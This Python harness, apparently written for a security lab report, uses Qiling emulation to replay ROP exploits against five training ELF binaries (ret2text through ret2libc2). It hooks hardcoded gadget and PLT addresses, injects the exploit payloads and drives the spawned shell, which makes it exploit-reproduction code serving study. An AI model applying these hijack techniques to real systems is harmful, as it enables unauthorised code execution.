#!/usr/bin/env python3
"""Run the five unmodified EX2A ELF samples with the supplied ROP payloads.

Primary exploit scripts (exp_*.py) use pwntools on a native Linux host.  This
file is the capture harness used when preparing the report on a Windows host:
Qiling 1.4.6 (Unicorn 2.1.4) executes the original 32-bit ELF instructions
against an Ubuntu 18.04 i386 glibc 2.27 sysroot, with a Debian dash i386
binary installed as the guest /bin/sh.  It is user-mode emulation, not a
native Linux kernel; the report labels the evidence accordingly.

Requirements: pip install qiling==1.4.6, and a Qiling x86_linux rootfs.
Usage:
    python capture_with_qiling.py --rootfs /path/to/x86_linux [--out evidence] [case ...]

Three clearly logged emulator shims are needed for faithful guest behaviour:
  * ret2shellcode: Linux honours PT_GNU_STACK=RWE with READ_IMPLIES_EXEC, so
    the readable buf2 page is executable; Qiling's strict segment mapping is
    updated to RWX for that page.
  * exit: Qiling on Windows uses os._exit for an exec'd child; the harness
    turns it into a Python exception so buffered evidence can be collected.
  * ret2syscall: execve(path, NULL, NULL) is accepted by Linux; Qiling's
    loader requires argv[0], so a one-word argv vector is materialised.
No target instruction or payload byte is changed by these shims.
"""
from __future__ import annotations

import argparse
import functools
import hashlib
import io
import json
import os
import shutil
import sys
import tempfile
import time
import traceback
from pathlib import Path

import payloads

HERE = Path(__file__).resolve().parent
SRC_ROOT = HERE.parent


def add_qiling_path() -> None:
    ql_path = os.environ.get("QILING_PATH")
    if ql_path:
        sys.path.insert(0, os.path.abspath(ql_path))


add_qiling_path()
from qiling import Qiling  # noqa: E402
from qiling.const import QL_VERBOSE  # noqa: E402
from unicorn import UC_PROT_ALL  # noqa: E402


class GuestExit(BaseException):
    def __init__(self, code: int = 0):
        self.code = code


class Capture(io.RawIOBase):
    """Byte sink implementing the small stream API Qiling uses for fd 0..2."""

    def __init__(self):
        self.buf = bytearray()

    def writable(self):
        return True

    def write(self, data):
        self.buf.extend(bytes(data))
        return len(data)

    def flush(self):
        return None

    def fileno(self):
        return 1

    def dup(self):
        return self

    def close(self):
        return None

    @property
    def closed(self):
        return False


class StagedStdin(io.RawIOBase):
    """A pipe-like stream: each chunk becomes available only on a later read.

    This models sending the overflow first and waiting for the spawned shell
    before typing commands.  Delivering everything in one read would let
    glibc's stdio buffer read ahead and strand the commands before execve.
    """

    def __init__(self, chunks):
        self.chunks = [bytes(c) for c in chunks]
        self.consumed = []

    def readable(self):
        return True

    def read(self, size=-1):
        if not self.chunks:
            return b""
        if size is None or size < 0:
            size = len(self.chunks[0])
        data = self.chunks[0][:size]
        self.chunks[0] = self.chunks[0][size:]
        if not self.chunks[0]:
            self.chunks.pop(0)
        self.consumed.append(data)
        return data

    def readinto(self, buffer):
        data = self.read(len(buffer))
        buffer[:len(data)] = data
        return len(data)

    def fileno(self):
        return 0

    def dup(self):
        return self

    def close(self):
        return None

    @property
    def closed(self):
        return False


def cstr(ql, address, limit=96):
    data = bytearray()
    for i in range(limit):
        byte = ql.mem.read(address + i, 1)[0]
        if byte == 0:
            break
        data.append(byte)
    return data.decode("latin1")


def regs_of(ql):
    r = ql.arch.regs
    return {"eip": r.eip, "esp": r.esp, "ebp": r.ebp, "eax": r.eax,
            "ebx": r.ebx, "ecx": r.ecx, "edx": r.edx}


def dwords(ql, address, count=4):
    return [ql.unpack32(ql.mem.read(address + 4 * i, 4)) for i in range(count)]


def run_guest(rootfs: str, source: Path, binary_name: str, chunks: list[bytes],
              setup_hooks=None, multithread: bool = True, timeout_us: int = 30_000_000):
    stage = Path(tempfile.mkdtemp(prefix="ex2a_ql_"))
    events = []
    cap = Capture()
    orig_exit = os._exit
    patches = []

    def fake_exit(code=0):
        raise GuestExit(code)

    os._exit = fake_exit
    status = None
    error = None
    t0 = time.time()
    try:
        if binary_name == "rop":
            # Qiling computes the static executable's guest path relative to
            # the rootfs, so stage it inside the sysroot on a writable copy.
            target = Path(rootfs) / "rop"
            shutil.copy2(source, target)
        else:
            target = stage / "target"
            shutil.copy2(source, target)
        ql = Qiling([str(target)], rootfs, verbose=QL_VERBOSE.OFF, multithread=multithread)
        ql.os.stdin = StagedStdin(chunks)
        ql.os.stdout = cap
        ql.os.stderr = cap
        if setup_hooks is not None:
            restore = setup_hooks(ql, events, patches)
        ql.run(timeout=timeout_us)
    except GuestExit as exc:
        status = f"guest_exit({exc.code})"
    except BaseException as exc:  # keep a reproducible failure record
        status = "emulator_error"
        error = f"{type(exc).__name__}: {exc}"
        traceback.print_exc(limit=12)
    finally:
        os._exit = orig_exit
        for restore in reversed(patches):
            restore()
        shutil.rmtree(stage, ignore_errors=True)
    elapsed = round(time.time() - t0, 3)
    return status, error, bytes(cap.buf), events, elapsed


def make_case(case: str):
    """Return (target relpath, binary basename, staged chunks, hooks, shims)."""
    marker = f"ROP_REPRO_OK_{case}".encode()
    # Each shell command is a separate chunk, as if typed after the shell ran.
    shell_commands = [
        b"echo " + marker + b"\n",
        b"pwd\n",
        b"echo $((6*7))\n",
        b"exit\n",
    ]

    if case == "ret2text":
        source_rel = payloads.RET2TEXT_TARGET
        payload = payloads.build_ret2text()
        chunks = [payload + b"\n"] + shell_commands
        shims = []

        def hooks(ql, events, patches):
            def at_site(ql):
                r = regs_of(ql)
                events.append({"event": "hijacked eip reaches system call site", "address": "0x0804863a",
                               "registers": r, "stack_top_before_mov": [hex(x) for x in dwords(ql, r["esp"], 2)]})
            def before_call(ql):
                r = regs_of(ql)
                arg = ql.unpack32(ql.mem.read(r["esp"], 4))
                events.append({"event": "call system@plt", "address": "0x08048641",
                               "esp_after_mov": hex(r["esp"]), "argument_pointer": hex(arg),
                               "argument_string": cstr(ql, arg)})
            ql.hook_address(at_site, 0x0804863A)
            ql.hook_address(before_call, 0x08048641)
        return source_rel, "ret2text", payload, chunks, hooks, shims

    if case == "ret2shellcode":
        source_rel = payloads.RET2SHELLCODE_TARGET
        payload = payloads.build_ret2shellcode()
        chunks = [payload + b"\n"] + shell_commands
        shims = ["PT_GNU_STACK=RWE -> READ_IMPLIES_EXEC; buf2 page 0x0804a000 set RWX"]

        def hooks(ql, events, patches):
            ql.mem.protect(0x0804A000, 0x1000, UC_PROT_ALL)
            def after_copy(ql):
                data = bytes(ql.mem.read(payloads.RET2SHELLCODE_BUF2, len(payloads.SHELLCODE)))
                events.append({"event": "strncpy returned; data at buf2", "buf2": hex(payloads.RET2SHELLCODE_BUF2),
                               "bytes": data.hex(), "equals_payload_shellcode": data == payloads.SHELLCODE})
            def execute_buf2(ql):
                r = regs_of(ql)
                data = bytes(ql.mem.read(r["eip"], 32))
                events.append({"event": "control transferred into buf2", "registers": r,
                               "memory_at_eip": data.hex(), "eip_equals_buf2": r["eip"] == payloads.RET2SHELLCODE_BUF2})
            ql.hook_address(after_copy, 0x080485B4)   # first instruction after strncpy
            ql.hook_address(execute_buf2, 0x0804A080)  # buf2 entry
        return source_rel, "ret2shellcode", payload, chunks, hooks, shims

    if case == "ret2syscall":
        source_rel = payloads.RET2SYSCALL_TARGET
        payload = payloads.build_ret2syscall()
        chunks = [payload + b"\n"] + shell_commands
        shims = ["execve(path, NULL, NULL) normalized to a one-element argv for Qiling's loader"]

        def hooks(ql, events, patches):
            import qiling.os.posix.syscall as syscalls_pkg
            original = syscalls_pkg.ql_syscall_execve
            state = {"armed": False}

            def after_original_gets(ql):
                # The first int 0x80 hits below belong to the guest loader;
                # record the chain only after main's own gets has returned.
                state["armed"] = True
            ql.hook_address(after_original_gets, 0x08048E9B)

            @functools.wraps(original)
            def normalized(ql, pathname, argv, envp):
                if argv == 0:
                    scratch = ql.arch.regs.esp - 0x80
                    ql.mem.write(scratch, payloads.p32(pathname) + payloads.p32(0))
                    events.append({"event": "execve syscall entered", "pathname": cstr(ql, pathname),
                                   "guest_ecx_argv": "NULL", "guest_edx_envp": "NULL",
                                   "shim": f"argv vector [{hex(pathname)}, 0] placed at {hex(scratch)}"})
                    argv = scratch
                return original(ql, pathname, argv, envp)

            syscalls_pkg.ql_syscall_execve = normalized
            patches.append(lambda: setattr(syscalls_pkg, "ql_syscall_execve", original))
            names = [(payloads.RET2SYSCALL_POP_EAX_RET, "pop eax; ret"),
                     (payloads.RET2SYSCALL_POP_ECX_EBX_RET, "pop ecx; pop ebx; ret"),
                     (payloads.RET2SYSCALL_POP_EDX_RET, "pop edx; ret"),
                     (payloads.RET2SYSCALL_INT80, "int 0x80")]
            for address, instruction in names:
                def hit(ql, address=address, instruction=instruction):
                    if not state["armed"]:
                        return
                    events.append({"event": "gadget entered", "address": hex(address),
                                   "instruction": instruction, "registers": regs_of(ql)})
                ql.hook_address(hit, address)
        return source_rel, "rop", payload, chunks, hooks, shims

    if case == "ret2libc1":
        source_rel = payloads.RET2LIBC1_TARGET
        payload = payloads.build_ret2libc1(extra_ret=False)
        chunks = [payload + b"\n"] + shell_commands
        shims = []

        def hooks(ql, events, patches):
            def at_system_plt(ql):
                r = regs_of(ql)
                words = dwords(ql, r["esp"], 2)
                events.append({"event": "system@plt entered via ret", "address": "0x08048460",
                               "registers": r, "dword_esp_return_slot": hex(words[0]),
                               "dword_esp_plus_4_argument": hex(words[1]), "argument_string": cstr(ql, words[1]),
                               "system_got": hex(ql.unpack32(ql.mem.read(0x0804A018, 4)))})
            ql.hook_address(at_system_plt, payloads.RET2LIBC1_SYSTEM_PLT)
        return source_rel, "ret2libc1", payload, chunks, hooks, shims

    if case == "ret2libc2":
        source_rel = payloads.RET2LIBC2_TARGET
        payload = payloads.build_ret2libc2("pop")
        chunks = [payload + b"\n", b"/bin/sh\n"] + shell_commands
        shims = []

        def hooks(ql, events, patches):
            gets_seen = []

            def at_gets_plt(ql):
                r = regs_of(ql)
                words = dwords(ql, r["esp"], 2)
                gets_seen.append(True)
                events.append({"event": "gets@plt entered", "call_number": len(gets_seen),
                               "address": "0x08048460", "registers": r,
                               "return_address": hex(words[0]), "argument_pointer": hex(words[1]),
                               "called_from_main": words[0] == 0x080486BF})

            def at_pop_ebx(ql):
                # _init's epilogue also executes this byte sequence while the
                # original program starts; only its later ROP use is relevant.
                if len(gets_seen) < 2:
                    return
                events.append({"event": "stack-balancing gadget entered", "address": "0x0804843d",
                               "instruction": "pop ebx; ret", "registers": regs_of(ql),
                               "stack_words_to_pop": [hex(x) for x in dwords(ql, ql.arch.regs.esp, 2)]})

            def at_system_plt(ql):
                r = regs_of(ql)
                words = dwords(ql, r["esp"], 2)
                events.append({"event": "system@plt entered via ret", "address": "0x08048490",
                               "registers": r, "dword_esp_return_slot": hex(words[0]),
                               "dword_esp_plus_4_argument": hex(words[1]), "argument_string": cstr(ql, words[1]),
                               "buf2_bytes": bytes(ql.mem.read(payloads.RET2LIBC2_BUF2, 8)).hex(),
                               "system_got": hex(ql.unpack32(ql.mem.read(0x0804A01C, 4)))})
            ql.hook_address(at_gets_plt, payloads.RET2LIBC2_GETS_PLT)
            ql.hook_address(at_pop_ebx, payloads.RET2LIBC2_POP_EBX_RET)
            ql.hook_address(at_system_plt, payloads.RET2LIBC2_SYSTEM_PLT)
        return source_rel, "ret2libc2", payload, chunks, hooks, shims

    raise ValueError(case)


CASES = ["ret2text", "ret2shellcode", "ret2syscall", "ret2libc1", "ret2libc2"]


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--rootfs", required=True, help="Qiling x86_linux rootfs (ASCII path recommended on Windows)")
    ap.add_argument("--out", default=str(HERE / "evidence"))
    ap.add_argument("cases", nargs="*", choices=CASES + [["all"]] if False else None)
    args = ap.parse_args()
    chosen = args.cases or CASES
    if "all" in chosen:
        chosen = CASES
    rootfs = os.path.abspath(args.rootfs)
    out_root = Path(args.out)
    out_root.mkdir(parents=True, exist_ok=True)
    summaries = []
    rc = 0
    for case in chosen:
        source_rel, binary_name, payload, chunks, hooks, shims = make_case(case)
        source = SRC_ROOT / Path(source_rel)
        sha_before = hashlib.sha256(source.read_bytes()).hexdigest()
        status, error, raw, events, elapsed = run_guest(
            rootfs, source, binary_name, chunks, setup_hooks=hooks, multithread=(binary_name != "rop"))
        sha_after = hashlib.sha256(source.read_bytes()).hexdigest()
        marker = f"ROP_REPRO_OK_{case}".encode()
        text = raw.decode("utf-8", "replace")
        proof = {
            "marker_echoed": marker in raw,
            "arithmetic_42_returned": b"\n42\n" in raw or b"$ 42\n" in raw,
            "pwd_root_returned": b"$ /\n" in raw,
            "status": status,
            "error": error,
        }
        ok = proof["marker_echoed"] and proof["arithmetic_42_returned"] and proof["pwd_root_returned"] and error is None and sha_before == sha_after
        case_dir = out_root / case
        case_dir.mkdir(parents=True, exist_ok=True)
        (case_dir / "raw_output.txt").write_text(raw.decode("latin1"), encoding="utf-8", newline="\n")
        (case_dir / "raw_output.hex").write_text(raw.hex() + "\n", encoding="ascii")
        record = {
            "case": case, "result": "PASS" if ok else "FAIL", "target": source_rel,
            "target_sha256_before": sha_before, "target_sha256_after": sha_after,
            "target_unchanged": sha_before == sha_after,
            "payload_len": len(payload), "payload_sha256": hashlib.sha256(payload).hexdigest(),
            "payload_hex": payload.hex(),
            "stdin_chunks_hex": [c.hex() for c in chunks],
            "emulator": "Qiling 1.4.6 / Unicorn 2.1.4, x86_32 user mode; guest libc 2.27 (Ubuntu GLIBC 2.27-3ubuntu1)",
            "run_status": status, "error": error, "elapsed_seconds": elapsed,
            "emulator_shims": shims, "checks": proof, "traced_events": events,
            "raw_output_latin1": raw.decode("latin1"),
        }
        (case_dir / "record.json").write_text(json.dumps(record, ensure_ascii=False, indent=2) + "\n", encoding="utf-8", newline="\n")
        summaries.append({k: v for k, v in record.items() if k not in ("traced_events", "raw_output_latin1", "stdin_chunks_hex", "payload_hex")})
        print(f"[{record['result']}] {case}: status={status} error={error} bytes={len(raw)} payload={len(payload)} elapsed={elapsed}s")
        print("  stdout:", repr(text))
        for ev in events:
            print("  event:", json.dumps(ev, ensure_ascii=False))
        if not ok:
            rc = 1
    if chosen == CASES:
        (out_root / "summary.json").write_text(json.dumps(summaries, ensure_ascii=False, indent=2) + "\n", encoding="utf-8", newline="\n")
    return rc


if __name__ == "__main__":
    raise SystemExit(main())
